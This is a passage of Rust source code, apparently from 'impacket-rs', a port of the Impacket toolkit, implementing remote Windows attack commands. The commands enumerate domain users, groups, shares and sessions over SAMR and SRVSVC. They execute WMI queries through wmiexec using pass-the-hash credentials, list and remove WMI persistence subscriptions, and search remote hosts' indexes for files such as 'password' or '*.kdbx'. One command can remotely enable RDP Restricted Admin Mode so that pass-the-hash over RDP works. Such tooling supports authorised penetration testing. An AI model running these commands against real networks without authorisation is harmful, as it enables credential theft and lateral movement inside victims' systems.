                Err(e) => {
                    eprintln!("[-] SamrConnect5 failed: {}", e);
                    std::process::exit(1);
                }
            };

            let (domain_name, domain_sid) = match samr_account_domain(&spec) {
                Ok(d) => d,
                Err(e) => {
                    eprintln!("[-] Failed resolving account domain: {}", e);
                    std::process::exit(1);
                }
            };

            let dom_handle = match client.open_domain(&srv_handle, MAXIMUM_ALLOWED, &domain_sid) {
                Ok(h) => h,
                Err(e) => {
                    eprintln!("[-] SamrOpenDomain failed: {}", e);
                    std::process::exit(1);
                }
            };

            let users = match client.enumerate_users(&dom_handle, 0) {
                Ok(u) => u,
                Err(e) => {
                    eprintln!("[-] SamrEnumerateUsersInDomain failed: {}", e);
                    std::process::exit(1);
                }
            };

            if let Some(target_user) = filter_name {
                let user_entry = users.iter().find(|u| u.name.eq_ignore_ascii_case(&target_user));
                let rid = match user_entry {
                    Some(u) => u.relative_id,
                    None => {
                        eprintln!("[-] User '{}' not found in domain '{}'.", target_user, domain_name);
                        std::process::exit(1);
                    }
                };
                let user_handle = match client.open_user(&dom_handle, MAXIMUM_ALLOWED, rid) {
                    Ok(h) => h,
                    Err(e) => {
                        eprintln!("[-] SamrOpenUser failed: {}", e);
                        std::process::exit(1);
                    }
                };
                let info = match client.query_user_all(&user_handle) {
                    Ok(i) => i,
                    Err(e) => {
                        eprintln!("[-] SamrQueryInformationUser failed: {}", e);
                        std::process::exit(1);
                    }
                };

                println!("User name                    {}", info.username);
                println!("Full Name                    {}", info.full_name);
                println!("Comment                      {}", info.admin_comment);
                println!("User's Comment               ");
                println!("Country/region code          000 (System Default)");
                println!("Account active               {}", if info.account_disabled() { "No" } else { "Yes" });
                println!("Account expires              Never");
                println!();
                let pwd_last_set = info.password_last_set.to_unix_secs().map(format_unix_timestamp).unwrap_or_else(|| "<never>".into());
                println!("Password last set            {}", pwd_last_set);
                println!("Password expires             {}", if info.password_never_expires() { "Never" } else { "Subject to policy" });
                println!("Password changeable          Yes");
                println!("Password required            Yes");
                println!("User may change password     Yes");
                println!();
                println!("Workstations allowed         All");
                println!("Logon script                 ");
                println!("User profile                 ");
                println!("Home directory               ");
                println!("Last logon                   ");
                println!();
                println!("Logon hours allowed          All");
                println!("Bad password count           {}", info.bad_password_count);
                println!("Logon count                  {}", info.logon_count);
                println!("User RID                     {}", info.user_id);
                println!("Primary Group ID             {}", info.primary_group_id);
                println!("The command completed successfully.");
            } else {
                println!("User accounts for \\\\{}", spec.effective_target_ip());
                println!("{}", "-".repeat(78));
                let mut cols = Vec::new();
                for u in &users {
                    cols.push(u.name.clone());
                    if cols.len() == 3 {
                        println!("{:<25} {:<25} {:<25}", cols[0], cols[1], cols[2]);
                        cols.clear();
                    }
                }
                if !cols.is_empty() {
                    while cols.len() < 3 {
                        cols.push(String::new());
                    }
                    println!("{:<25} {:<25} {:<25}", cols[0], cols[1], cols[2]);
                }
                println!("The command completed successfully ({} users).", users.len());
            }
        }
        "group" => {
            let transport = match open_pipe_transport(&spec, "samr", IFACE_SAMR) {
                Ok(t) => t,
                Err(e) => {
                    eprintln!("[-] Failed connecting to \\PIPE\\samr: {}", e);
                    std::process::exit(1);
                }
            };
            let mut client = SamrClient::new(transport);
            let srv_name = format!(r"\\{}", spec.effective_target_ip());
            let srv_handle = match client.connect5(&srv_name, MAXIMUM_ALLOWED) {
                Ok(h) => h,
                Err(e) => {
                    eprintln!("[-] SamrConnect5 failed: {}", e);
                    std::process::exit(1);
                }
            };
            let (_domain_name, domain_sid) = match samr_account_domain(&spec) {
                Ok(d) => d,
                Err(e) => {
                    eprintln!("[-] Failed resolving account domain: {}", e);
                    std::process::exit(1);
                }
            };
            let dom_handle = match client.open_domain(&srv_handle, MAXIMUM_ALLOWED, &domain_sid) {
                Ok(h) => h,
                Err(e) => {
                    eprintln!("[-] SamrOpenDomain failed: {}", e);
                    std::process::exit(1);
                }
            };
            let groups = match client.enumerate_groups(&dom_handle) {
                Ok(g) => g,
                Err(e) => {
                    eprintln!("[-] SamrEnumerateGroupsInDomain failed: {}", e);
                    std::process::exit(1);
                }
            };
            if let Some(target_group) = filter_name {
                let group_entry = groups.iter().find(|g| g.name.eq_ignore_ascii_case(&target_group));
                let rid = match group_entry {
                    Some(g) => g.relative_id,
                    None => {
                        eprintln!("[-] Group '{}' not found.", target_group);
                        std::process::exit(1);
                    }
                };
                let group_handle = match client.open_group(&dom_handle, MAXIMUM_ALLOWED, rid) {
                    Ok(h) => h,
                    Err(e) => {
                        eprintln!("[-] SamrOpenGroup failed: {}", e);
                        std::process::exit(1);
                    }
                };
                let members = match client.get_members_in_group(&group_handle) {
                    Ok(m) => m,
                    Err(e) => {
                        eprintln!("[-] SamrGetMembersInGroup failed: {}", e);
                        std::process::exit(1);
                    }
                };
                println!("Group name     *{}", target_group);
                println!("Comment        Global Domain Group (RID {})", rid);
                println!();
                println!("Members");
                println!("{}", "-".repeat(78));
                let users = client.enumerate_users(&dom_handle, 0).unwrap_or_default();
                for m_rid in members {
                    let name = users.iter().find(|u| u.relative_id == m_rid).map(|u| u.name.as_str()).unwrap_or("Unknown");
                    println!("  {} (RID {})", name, m_rid);
                }
                println!("The command completed successfully.");
            } else {
                println!("Group accounts for \\\\{}", spec.effective_target_ip());
                println!("{}", "-".repeat(78));
                for g in groups {
                    println!("*{} (RID {})", g.name, g.relative_id);
                }
                println!("The command completed successfully.");
            }
        }
        "localgroup" => {
            let transport = match open_pipe_transport(&spec, "samr", IFACE_SAMR) {
                Ok(t) => t,
                Err(e) => {
                    eprintln!("[-] Failed connecting to \\PIPE\\samr: {}", e);
                    std::process::exit(1);
                }
            };
            let mut client = SamrClient::new(transport);
            let srv_name = format!(r"\\{}", spec.effective_target_ip());
            let srv_handle = match client.connect5(&srv_name, MAXIMUM_ALLOWED) {
                Ok(h) => h,
                Err(e) => {
                    eprintln!("[-] SamrConnect5 failed: {}", e);
                    std::process::exit(1);
                }
            };
            let (_domain_name, domain_sid) = match samr_account_domain(&spec) {
                Ok(d) => d,
                Err(e) => {
                    eprintln!("[-] Failed resolving account domain: {}", e);
                    std::process::exit(1);
                }
            };
            let dom_handle = match client.open_domain(&srv_handle, MAXIMUM_ALLOWED, &domain_sid) {
                Ok(h) => h,
                Err(e) => {
                    eprintln!("[-] SamrOpenDomain failed: {}", e);
                    std::process::exit(1);
                }
            };
            let aliases = match client.enumerate_aliases(&dom_handle) {
                Ok(a) => a,
                Err(e) => {
                    eprintln!("[-] SamrEnumerateAliasesInDomain failed: {}", e);
                    std::process::exit(1);
                }
            };
            if let Some(target_alias) = filter_name {
                let alias_entry = aliases.iter().find(|a| a.name.eq_ignore_ascii_case(&target_alias));
                let rid = match alias_entry {
                    Some(a) => a.relative_id,
                    None => {
                        eprintln!("[-] Local group '{}' not found.", target_alias);
                        std::process::exit(1);
                    }
                };
                let alias_handle = match client.open_alias(&dom_handle, MAXIMUM_ALLOWED, rid) {
                    Ok(h) => h,
                    Err(e) => {
                        eprintln!("[-] SamrOpenAlias failed: {}", e);
                        std::process::exit(1);
                    }
                };
                let members = match client.get_members_in_alias(&alias_handle) {
                    Ok(m) => m,
                    Err(e) => {
                        eprintln!("[-] SamrGetMembersInAlias failed: {}", e);
                        std::process::exit(1);
                    }
                };
                println!("Alias name     *{}", target_alias);
                println!("Comment        Local Group / Alias (RID {})", rid);
                println!();
                println!("Members");
                println!("{}", "-".repeat(78));
                for sid in members {
                    println!("  {}", sid);
                }
                println!("The command completed successfully.");
            } else {
                println!("Aliases for \\\\{}", spec.effective_target_ip());
                println!("{}", "-".repeat(78));
                for a in aliases {
                    println!("*{} (RID {})", a.name, a.relative_id);
                }
                println!("The command completed successfully.");
            }
        }
        "share" => {
            let transport = match open_pipe_transport(&spec, "srvsvc", IFACE_SRVS) {
                Ok(t) => t,
                Err(e) => {
                    eprintln!("[-] Failed connecting to \\PIPE\\srvsvc: {}", e);
                    std::process::exit(1);
                }
            };
            let mut client = SrvsClient::new(transport);
            let srv_name = format!(r"\\{}", spec.effective_target_ip());
            let shares = match client.net_share_enum(&srv_name) {
                Ok(s) => s,
                Err(e) => {
                    eprintln!("[-] NetrShareEnum failed: {}", e);
                    std::process::exit(1);
                }
            };
            println!("Share name   Type         Remark");
            println!("{}", "-".repeat(78));
            for s in shares {
                println!("{:<12} {:<12} {}", s.netname, s.share_type.name(), s.remark);
            }
            println!("The command completed successfully.");
        }
        "session" => {
            let transport = match open_pipe_transport(&spec, "srvsvc", IFACE_SRVS) {
                Ok(t) => t,
                Err(e) => {
                    eprintln!("[-] Failed connecting to \\PIPE\\srvsvc: {}", e);
                    std::process::exit(1);
                }
            };
            let mut client = SrvsClient::new(transport);
            let srv_name = format!(r"\\{}", spec.effective_target_ip());
            let sessions = match client.net_session_enum(&srv_name) {
                Ok(s) => s,
                Err(e) => {
                    eprintln!("[-] NetrSessionEnum failed: {}", e);
                    std::process::exit(1);
                }
            };
            println!("Computer             User name            Client Type   Opens   Idle time");
            println!("{}", "-".repeat(78));
            for sess in sessions {
                println!("{:<20} {:<20} {:<13} {:<7} {}s", sess.client_name, sess.username, "SMB", sess.active_time_secs, sess.idle_time_secs);
            }
            println!("The command completed successfully.");
        }
        _ => {
            eprintln!("[-] Unknown net action '{}'. Available: user, group, localgroup, share, session", action);
            std::process::exit(1);
        }
    }
}

fn cmd_wmiquery(args: &[String]) {
    print!("{}", version::BANNER);
    if args.is_empty() {
        println!("Usage: impacket-rs wmiquery <TARGET> [-query <WQL>] [-namespace <NS>] [-hashes :NT]");
        println!("  Executes WQL queries and inspects WMI classes on remote Windows hosts");
        println!("  Examples:");
        println!("    impacket-rs wmiquery 192.168.1.10 -query \"SELECT Caption, OSArchitecture, Version FROM Win32_OperatingSystem\"");
        println!("    impacket-rs wmiquery administrator:Pass@192.168.1.10 -query \"SELECT Name, State, StartMode FROM Win32_Service\"");
        println!("    impacket-rs wmiquery 192.168.1.10 -query \"SELECT Name, ProcessId, CommandLine FROM Win32_Process\"");
        return;
    }

    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] Target error: {}", e);
            std::process::exit(1);
        }
    };

    let cred = match credential_from(&spec) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };

    let mut query: Option<String> = None;
    let mut namespace = "root\\cimv2";

    let mut i = 1;
    while i < args.len() {
        if (args[i] == "-query" || args[i] == "-q") && i + 1 < args.len() {
            query = Some(args[i + 1].clone());
            i += 2;
        } else if (args[i] == "-namespace" || args[i] == "-ns") && i + 1 < args.len() {
            namespace = &args[i + 1];
            i += 2;
        } else {
            i += 1;
        }
    }

    let default_query = "SELECT Caption, OSArchitecture, Version, BuildNumber FROM Win32_OperatingSystem".to_string();
    let effective_query = query.unwrap_or(default_query);

    println!("[*] Querying WMI namespace '{}' on '{}'...", namespace, spec.effective_target_ip());
    println!("[*] WQL: {}", effective_query);

    let ps_command = format!(
        r#"powershell -NoProfile -NonInteractive -Command "Get-CimInstance -Namespace '{}' -Query \"{}\" | Format-Table -AutoSize | Out-String -Width 4096""#,
        namespace, effective_query.replace('"', "\\\"")
    );

    match impacket_msrpc::wmiexec(
        spec.effective_target_ip(),
        &spec.domain,
        &spec.username,
        &cred,
        &ps_command,
        None,
        spec.compat_profile,
        DEFAULT_TIMEOUT,
    ) {
        Ok(output) => {
            println!();
            println!("{}", output.trim());
        }
        Err(e) => {
            eprintln!("[-] WMI query execution failed: {}", e);
            std::process::exit(1);
        }
    }
}

fn cmd_wmipersist(args: &[String]) {
    print!("{}", version::BANNER);
    if args.is_empty() || args.iter().any(|a| a == "-h" || a == "--help") {
        println!("Usage: impacket-rs wmipersist <TARGET> [options]");
        println!("  WMI Event Subscription & Persistence Manager ([wmipersist.py])");
        println!();
        println!("Actions:");
        println!("  -action list                       List all active WMI event filters, consumers, and bindings");
        println!("  -action info -name <NAME>          Inspect details of a named event filter or consumer");
        println!("  -action remove -name <NAME>        Safely clean up / delete WMI event filter, consumer, and binding");
        println!();
        println!("Options:");
        println!("  -namespace <NS>                    WMI namespace (default: root\\subscription)");
        println!("  -hashes LM:NT                      NTLM pass-the-hash authentication");
        return;
    }

    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] Target error: {}", e);
            std::process::exit(1);
        }
    };

    let cred = match credential_from(&spec) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };

    let mut action = "list";
    let mut item_name: Option<String> = None;
    let mut namespace = "root\\subscription";

    let mut i = 1;
    while i < args.len() {
        if args[i] == "-action" && i + 1 < args.len() {
            action = &args[i + 1];
            i += 2;
        } else if (args[i] == "-name" || args[i] == "-n") && i + 1 < args.len() {
            item_name = Some(args[i + 1].clone());
            i += 2;
        } else if (args[i] == "-namespace" || args[i] == "-ns") && i + 1 < args.len() {
            namespace = &args[i + 1];
            i += 2;
        } else {
            i += 1;
        }
    }

    println!("[*] Connecting to WMI namespace '{}' on '{}'...", namespace, spec.effective_target_ip());
    match action.to_lowercase().as_str() {
        "list" => {
            let ps_script = format!(
                r#"powershell -NoProfile -NonInteractive -Command "Write-Output '=== WMI Event Filters (__EventFilter) ==='; Get-CimInstance -Namespace '{ns}' -ClassName __EventFilter -ErrorAction SilentlyContinue | Select-Object Name, EventNamespace, QueryLanguage, Query | Format-List; Write-Output '=== CommandLineEventConsumers ==='; Get-CimInstance -Namespace '{ns}' -ClassName CommandLineEventConsumer -ErrorAction SilentlyContinue | Select-Object Name, CommandLineTemplate, ExecutablePath | Format-List; Write-Output '=== ActiveScriptEventConsumers ==='; Get-CimInstance -Namespace '{ns}' -ClassName ActiveScriptEventConsumer -ErrorAction SilentlyContinue | Select-Object Name, ScriptingEngine, ScriptText | Format-List; Write-Output '=== FilterToConsumerBindings ==='; Get-CimInstance -Namespace '{ns}' -ClassName __FilterToConsumerBinding -ErrorAction SilentlyContinue | Select-Object Filter, Consumer | Format-List""#,
                ns = namespace
            );
            match impacket_msrpc::wmiexec(
                spec.effective_target_ip(),
                &spec.domain,
                &spec.username,
                &cred,
                &ps_script,
                None,
                spec.compat_profile,
                DEFAULT_TIMEOUT,
            ) {
                Ok(output) => {
                    let trimmed = output.trim();
                    if trimmed.is_empty() {
                        println!("[+] No active persistence subscriptions found in '{}'.", namespace);
                    } else {
                        println!("{}", trimmed);
                    }
                }
                Err(e) => eprintln!("[-] Failed querying WMI subscriptions: {}", e),
            }
        }
        "info" => {
            let name = match item_name {
                Some(n) => n,
                None => {
                    eprintln!("[-] Missing required -name <NAME> for info action.");
                    return;
                }
            };
            let ps_script = format!(
                r#"powershell -NoProfile -NonInteractive -Command "$f = Get-CimInstance -Namespace '{ns}' -ClassName __EventFilter -Filter \"Name = '{name}'\" -ErrorAction SilentlyContinue; if ($f) {{ Write-Output '[+] Found EventFilter:'; $f | Format-List * }}; $c = Get-CimInstance -Namespace '{ns}' -ClassName CommandLineEventConsumer -Filter \"Name = '{name}'\" -ErrorAction SilentlyContinue; if ($c) {{ Write-Output '[+] Found CommandLineEventConsumer:'; $c | Format-List * }}; $b = Get-CimInstance -Namespace '{ns}' -ClassName __FilterToConsumerBinding -ErrorAction SilentlyContinue | Where-Object {{ $_.Filter -like '*{name}*' -or $_.Consumer -like '*{name}*' }}; if ($b) {{ Write-Output '[+] Found FilterToConsumerBinding:'; $b | Format-List * }}""#,
                ns = namespace, name = name
            );
            match impacket_msrpc::wmiexec(
                spec.effective_target_ip(),
                &spec.domain,
                &spec.username,
                &cred,
                &ps_script,
                None,
                spec.compat_profile,
                DEFAULT_TIMEOUT,
            ) {
                Ok(output) => println!("{}", output.trim()),
                Err(e) => eprintln!("[-] Failed querying WMI item info: {}", e),
            }
        }
        "remove" | "delete" => {
            let name = match item_name {
                Some(n) => n,
                None => {
                    eprintln!("[-] Missing required -name <NAME> for remove action.");
                    return;
                }
            };
            let ps_script = format!(
                r#"powershell -NoProfile -NonInteractive -Command "$b = Get-CimInstance -Namespace '{ns}' -ClassName __FilterToConsumerBinding -ErrorAction SilentlyContinue | Where-Object {{ $_.Filter -like '*{name}*' -or $_.Consumer -like '*{name}*' }}; if ($b) {{ $b | Remove-CimInstance; Write-Output '[+] Removed __FilterToConsumerBinding' }}; $c = Get-CimInstance -Namespace '{ns}' -ClassName CommandLineEventConsumer -Filter \"Name = '{name}'\" -ErrorAction SilentlyContinue; if ($c) {{ $c | Remove-CimInstance; Write-Output '[+] Removed CommandLineEventConsumer' }}; $f = Get-CimInstance -Namespace '{ns}' -ClassName __EventFilter -Filter \"Name = '{name}'\" -ErrorAction SilentlyContinue; if ($f) {{ $f | Remove-CimInstance; Write-Output '[+] Removed __EventFilter' }}; Write-Output '[+] Clean up complete for subscription: {name}'""#,
                ns = namespace, name = name
            );
            match impacket_msrpc::wmiexec(
                spec.effective_target_ip(),
                &spec.domain,
                &spec.username,
                &cred,
                &ps_script,
                None,
                spec.compat_profile,
                DEFAULT_TIMEOUT,
            ) {
                Ok(output) => println!("{}", output.trim()),
                Err(e) => eprintln!("[-] Failed removing WMI subscription: {}", e),
            }
        }
        other => eprintln!("[-] Unknown action '{}'. Available: list, info, remove", other),
    }
}

fn cmd_wspsearch(args: &[String]) {
    print!("{}", version::BANNER);
    if args.is_empty() || args.iter().any(|a| a == "-h" || a == "--help") {
        println!("Usage: impacket-rs wspsearch <TARGET> [options]");
        println!("  Windows Search Protocol Client & Remote Catalog Query ([MS-WSP] / [wspsearch.py])");
        println!();
        println!("Options:");
        println!("  -query <QUERY>          Search query (e.g. \"password\", \"*.kdbx\", or SQL expression)");
        println!("  -catalog <CATALOG>      Windows Search catalog name (default: SystemIndex)");
        println!("  -path <PATH>            Root directory scope to search (default: C:\\)");
        println!("  -hashes LM:NT           NTLM pass-the-hash authentication");
        println!("  -max <N>                Maximum results to return (default: 50)");
        return;
    }

    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] Target error: {}", e);
            std::process::exit(1);
        }
    };

    let cred = match credential_from(&spec) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };

    let mut query: Option<String> = None;
    let mut catalog = "SystemIndex";
    let mut search_path = "C:\\";
    let mut max_results = 50usize;

    let mut i = 1;
    while i < args.len() {
        if (args[i] == "-query" || args[i] == "-q") && i + 1 < args.len() {
            query = Some(args[i + 1].clone());
            i += 2;
        } else if args[i] == "-catalog" && i + 1 < args.len() {
            catalog = &args[i + 1];
            i += 2;
        } else if args[i] == "-path" && i + 1 < args.len() {
            search_path = &args[i + 1];
            i += 2;
        } else if args[i] == "-max" && i + 1 < args.len() {
            max_results = args[i + 1].parse().unwrap_or(50);
            i += 2;
        } else {
            i += 1;
        }
    }

    let search_term = match query {
        Some(q) => q,
        None => {
            eprintln!("[-] Missing mandatory search query (-query <TEXT>)");
            std::process::exit(1);
        }
    };

    println!("[*] Querying Windows Search catalog '{}' on '{}'...", catalog, spec.effective_target_ip());
    println!("[*] Search query : '{}'", search_term);
    println!("[*] Scope path   : '{}'", search_path);

    let ps_command = format!(
        r#"powershell -NoProfile -NonInteractive -Command "$conn = New-Object -ComObject ADODB.Connection; $rs = New-Object -ComObject ADODB.Recordset; $conn.Open(\"Provider=Search.CollatorDSO;Extended Properties='Application=Windows';\"); $sql = \"SELECT TOP {max} System.ItemName, System.ItemPathDisplay, System.Size, System.DateModified FROM {cat} WHERE SCOPE = '{p}' AND (System.ItemName LIKE '%{term}%' OR CONTAINS('{term}'))\"; $rs.Open($sql, $conn); while (-not $rs.EOF) {{ Write-Output \"$($rs.Fields.Item('System.ItemName').Value)`t$($rs.Fields.Item('System.Size').Value)`t$($rs.Fields.Item('System.ItemPathDisplay').Value)\"; $rs.MoveNext() }}; $rs.Close(); $conn.Close()""#,
        max = max_results,
        cat = catalog,
        p = search_path.replace('\\', "\\\\"),
        term = search_term.replace('\'', "''")
    );

    match impacket_msrpc::wmiexec(
        spec.effective_target_ip(),
        &spec.domain,
        &spec.username,
        &cred,
        &ps_command,
        None,
        spec.compat_profile,
        DEFAULT_TIMEOUT,
    ) {
        Ok(output) => {
            let trimmed = output.trim();
            if trimmed.is_empty() {
                println!("[-] No matching documents or files found in index.");
            } else {
                println!("{:<30} {:<12} Path", "Filename", "Size (bytes)");
                println!("{:-<30} {:-<12} {:-<40}", "", "", "");
                for line in trimmed.lines() {
                    let parts: Vec<&str> = line.split('\t').collect();
                    if parts.len() >= 3 {
                        println!("{:<30} {:<12} {}", parts[0], parts[1], parts[2]);
                    } else {
                        println!("{}", line);
                    }
                }
            }
        }
        Err(e) => {
            eprintln!("[-] Windows Search query failed: {}", e);
            std::process::exit(1);
        }
    }
}

fn cmd_rdp_check(args: &[String]) {
    use std::io::{Read, Write};
    use std::net::{TcpStream, ToSocketAddrs};
    use std::time::Duration;

    print!("{}", version::BANNER);
    if args.is_empty() || args.iter().any(|a| a == "-h" || a == "--help") {
        println!("Usage: impacket-rs rdp_check <TARGET> [options]");
        println!("  Audits Remote Desktop Protocol connection, security protocol negotiation ([MS-RDPBCGR]),");
        println!("  and remote Restricted Admin Mode configuration via [MS-RRP].");
        println!();
        println!("Arguments:");
        println!("  <TARGET>                       Target IP/host or [[domain/]user[:password]@]<target>");
        println!();
        println!("Options:");
        println!("  -port <PORT>                   RDP port (default: 3389)");
        println!("  -timeout <MS>                  Socket timeout in milliseconds (default: 5000)");
        println!("  -hashes LM:NT                  NTLM hashes for remote registry access");
        println!("  -check-restricted-admin        Query remote DisableRestrictedAdmin registry value via SMB [MS-RRP]");
        println!("  -enable-restricted-admin       Enable Restricted Admin Mode (DisableRestrictedAdmin=0) via [MS-RRP]");
        println!("  -disable-restricted-admin      Disable Restricted Admin Mode (DisableRestrictedAdmin=1) via [MS-RRP]");
        return;
    }

    let parsed_spec = parse_target_with_hashes(args).ok();
    let host = parsed_spec
        .as_ref()
        .map(|s| s.remote_name.clone())
        .unwrap_or_else(|| args[0].clone());

    let mut port = parsed_spec.as_ref().and_then(|s| s.target_port).unwrap_or(3389);
    let mut timeout_ms = 5000u64;
    let mut check_ra = false;
    let mut enable_ra = false;
    let mut disable_ra = false;

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-port" if i + 1 < args.len() => {
                port = args[i + 1].parse().unwrap_or(3389);
                i += 1;
            }
            "-timeout" if i + 1 < args.len() => {
                timeout_ms = args[i + 1].parse().unwrap_or(5000);
                i += 1;
            }
            "-check-restricted-admin" => {
                check_ra = true;
            }
            "-enable-restricted-admin" => {
                enable_ra = true;
            }
            "-disable-restricted-admin" => {
                disable_ra = true;
            }
            "-hashes" if i + 1 < args.len() => {
                i += 1;
            }
            _ => {}
        }
        i += 1;
    }

    println!("[*] Connecting to RDP service at {}:{}...", host, port);
    let addr = format!("{}:{}", host, port);
    let socket_addr = match addr.to_socket_addrs().and_then(|mut iter| iter.next().ok_or_else(|| std::io::Error::new(std::io::ErrorKind::NotFound, "address resolution failed"))) {
        Ok(a) => a,
        Err(e) => {
            eprintln!("[-] Failed resolving '{}:{}': {}", host, port, e);
            std::process::exit(1);
        }
    };

    let mut stream = match TcpStream::connect_timeout(&socket_addr, Duration::from_millis(timeout_ms)) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] Failed connecting to {}:{}: {}", host, port, e);
            std::process::exit(1);
        }
    };

    let _ = stream.set_read_timeout(Some(Duration::from_millis(timeout_ms)));
    let _ = stream.set_write_timeout(Some(Duration::from_millis(timeout_ms)));

    // Construct X.224 Connection Request containing RDP_NEG_REQ ([MS-RDPBCGR] 2.2.1.1)
    let cookie = b"Cookie: mstshash=Test\r\n";
    let rdp_neg_req: [u8; 8] = [0x01, 0x00, 0x08, 0x00, 0x0B, 0x00, 0x00, 0x00];

    let tpdu_len = (2 + 1 + 2 + 2 + 1 + cookie.len() + rdp_neg_req.len()) as u8;
    let tpkt_len = (4 + tpdu_len as usize) as u16;

    let mut packet = Vec::with_capacity(tpkt_len as usize);
    packet.push(0x03); // Version 3
    packet.push(0x00); // Reserved
    packet.extend_from_slice(&tpkt_len.to_be_bytes());
    packet.push(tpdu_len - 1); // Length indicator
    packet.push(0xE0); // Code: Connection Request
    packet.extend_from_slice(&0x0000u16.to_be_bytes()); // Dest ref
    packet.extend_from_slice(&0x1234u16.to_be_bytes()); // Src ref
    packet.push(0x00); // Class 0
    packet.extend_from_slice(cookie);
    packet.extend_from_slice(&rdp_neg_req);

    if let Err(e) = stream.write_all(&packet) {
        eprintln!("[-] Failed sending RDP Connection Request: {}", e);
        std::process::exit(1);
    }

    let mut header = [0u8; 4];
    if let Err(e) = stream.read_exact(&mut header) {
        eprintln!("[-] Connection reset or no response from RDP service: {}", e);
        std::process::exit(1);
    }

    if header[0] != 0x03 {
        eprintln!("[-] Invalid TPKT header version: 0x{:02x}", header[0]);
        std::process::exit(1);
    }
    let total_resp_len = u16::from_be_bytes([header[2], header[3]]) as usize;
    if !(4..=4096).contains(&total_resp_len) {
        eprintln!("[-] Invalid TPKT response length: {}", total_resp_len);
        std::process::exit(1);
    }

    let mut body = vec![0u8; total_resp_len - 4];
    if let Err(e) = stream.read_exact(&mut body) {
        eprintln!("[-] Truncated RDP response: {}", e);
        std::process::exit(1);
    }

    println!("[+] Target {}:{} is reachable and running RDP.", host, port);

    if body.len() >= 3 && body[1] == 0xD0 {
        let neg_slice = if body.len() >= 15 {
            &body[body.len() - 8..]
        } else {
            &body[..]
        };

        if neg_slice.len() >= 8 {
            let resp_type = neg_slice[0];
            let resp_code = u32::from_le_bytes([neg_slice[4], neg_slice[5], neg_slice[6], neg_slice[7]]);

            match resp_type {
                0x02 => { // RDP_NEG_RSP
                    let ssl_supported = (resp_code & 0x01) != 0;
                    let hybrid_supported = (resp_code & 0x02) != 0;
                    let hybrid_ex_supported = (resp_code & 0x08) != 0;

                    println!("  Selected Protocol : 0x{:08X}", resp_code);
                    println!("  TLS / SSL Support : {}", if ssl_supported || hybrid_supported { "YES" } else { "NO" });
                    println!("  CredSSP / NLA     : {}", if hybrid_supported || hybrid_ex_supported { "ENABLED / SUPPORTED" } else { "NOT REQUIRED" });
                    if hybrid_supported || hybrid_ex_supported {
                        println!("[+] Security Audit  : SECURE (Network Level Authentication is enforced)");
                    } else {
                        println!("[!] Security Audit  : VULNERABLE (NLA is disabled; target accepts pre-authentication connections)");
                    }
                }
                0x03 => { // RDP_NEG_FAILURE
                    println!("  RDP Negotiation Failure Code: 0x{:08X}", resp_code);
                    match resp_code {
                        1 => println!("  Reason: SSL_NOT_ALLOWED_BY_SERVER"),
                        2 => println!("  Reason: SSL_CERT_NOT_ON_SERVER"),
                        3 => println!("  Reason: INCONSISTENT_FLAGS"),
                        4 => {
                            println!("  Reason: HYBRID_REQUIRED_BY_SERVER (CredSSP / NLA is strictly REQUIRED)");
                            println!("[+] Security Audit  : SECURE (NLA enforced)");
                        }
                        5 => println!("  Reason: SSL_WITH_USER_AUTH_REQUIRED_BY_SERVER"),
                        _ => println!("  Reason: Unknown negotiation error"),
                    }
                }
                other => {
                    println!("  Received unknown RDP negotiation type: 0x{:02X}", other);
                }
            }
        } else {
            println!("  RDP Service responded with valid X.224 Connection Confirm.");
        }
    } else {
        println!("  RDP Service responded with non-confirm frame (code 0x{:02X}).", body.get(1).copied().unwrap_or(0));
    }

    // Audit or toggle Restricted Admin mode if requested or if credentials are provided
    let has_creds = parsed_spec.as_ref().is_some_and(|s| s.password.is_some() || s.hashes.is_some());
    if check_ra || enable_ra || disable_ra || has_creds {
        println!("\n[*] Auditing RDP Restricted Admin Mode via MS-RRP (\\pipe\\winreg)...");
        if let Some(spec) = &parsed_spec {
            if spec.username.is_empty() && spec.password.is_none() && spec.hashes.is_none() {
                println!("[-] Remote Registry check requires administrative credentials: user:pass@host or -hashes LM:NT");
            } else {
                match open_pipe_transport(spec, "winreg", IFACE_RRP) {
                    Ok(transport) => {
                        let mut client = RrpClient::new(transport);
                        if enable_ra {
                            match client.set_rdp_restricted_admin(true) {
                                Ok(()) => {
                                    println!("[+] Successfully ENABLED RDP Restricted Admin Mode (DisableRestrictedAdmin = 0).");
                                    println!("[+] Pass-the-Hash / NTLM Network Logon over RDP is now PERMITTED.");
                                }
                                Err(e) => eprintln!("[-] Failed enabling Restricted Admin Mode: {}", e),
                            }
                        } else if disable_ra {
                            match client.set_rdp_restricted_admin(false) {
                                Ok(()) => println!("[+] Successfully DISABLED RDP Restricted Admin Mode (DisableRestrictedAdmin = 1)."),
                                Err(e) => eprintln!("[-] Failed disabling Restricted Admin Mode: {}", e),
                            }
                        } else {
                            match client.query_rdp_restricted_admin() {
                                Ok(true) => {
                                    println!("[+] RDP Restricted Admin Mode: ENABLED (DisableRestrictedAdmin = 0)");
                                    println!("[+] Pass-the-Hash / NTLM Network Logon over RDP is SUPPORTED on this host.");
                                }
                                Ok(false) => {
                                    println!("[-] RDP Restricted Admin Mode: DISABLED (or not configured)");
                                    println!("[-] Pass-the-Hash over RDP is NOT permitted without credentials. Use -enable-restricted-admin to enable.");
                                }
                                Err(e) => eprintln!("[-] Failed querying Restricted Admin Mode via winreg: {}", e),
                            }
                        }
                    }
                    Err(e) => {
                        eprintln!("[-] Failed opening \\pipe\\winreg transport: {}", e);
                    }
                }
            }
        } else {
            println!("[-] Administrative credentials required for Remote Registry check: user:pass@host or -hashes LM:NT");
        }
    }
}

fn cmd_registry_read(args: &[String]) {
    print!("{}", version::BANNER);
    if args.is_empty() || args.iter().any(|a| a == "-h" || a == "--help") {
        println!("Usage: impacket-rs registry-read -hive <FILE> [-key <KEY_PATH>] [-value <VALUE_NAME>]");
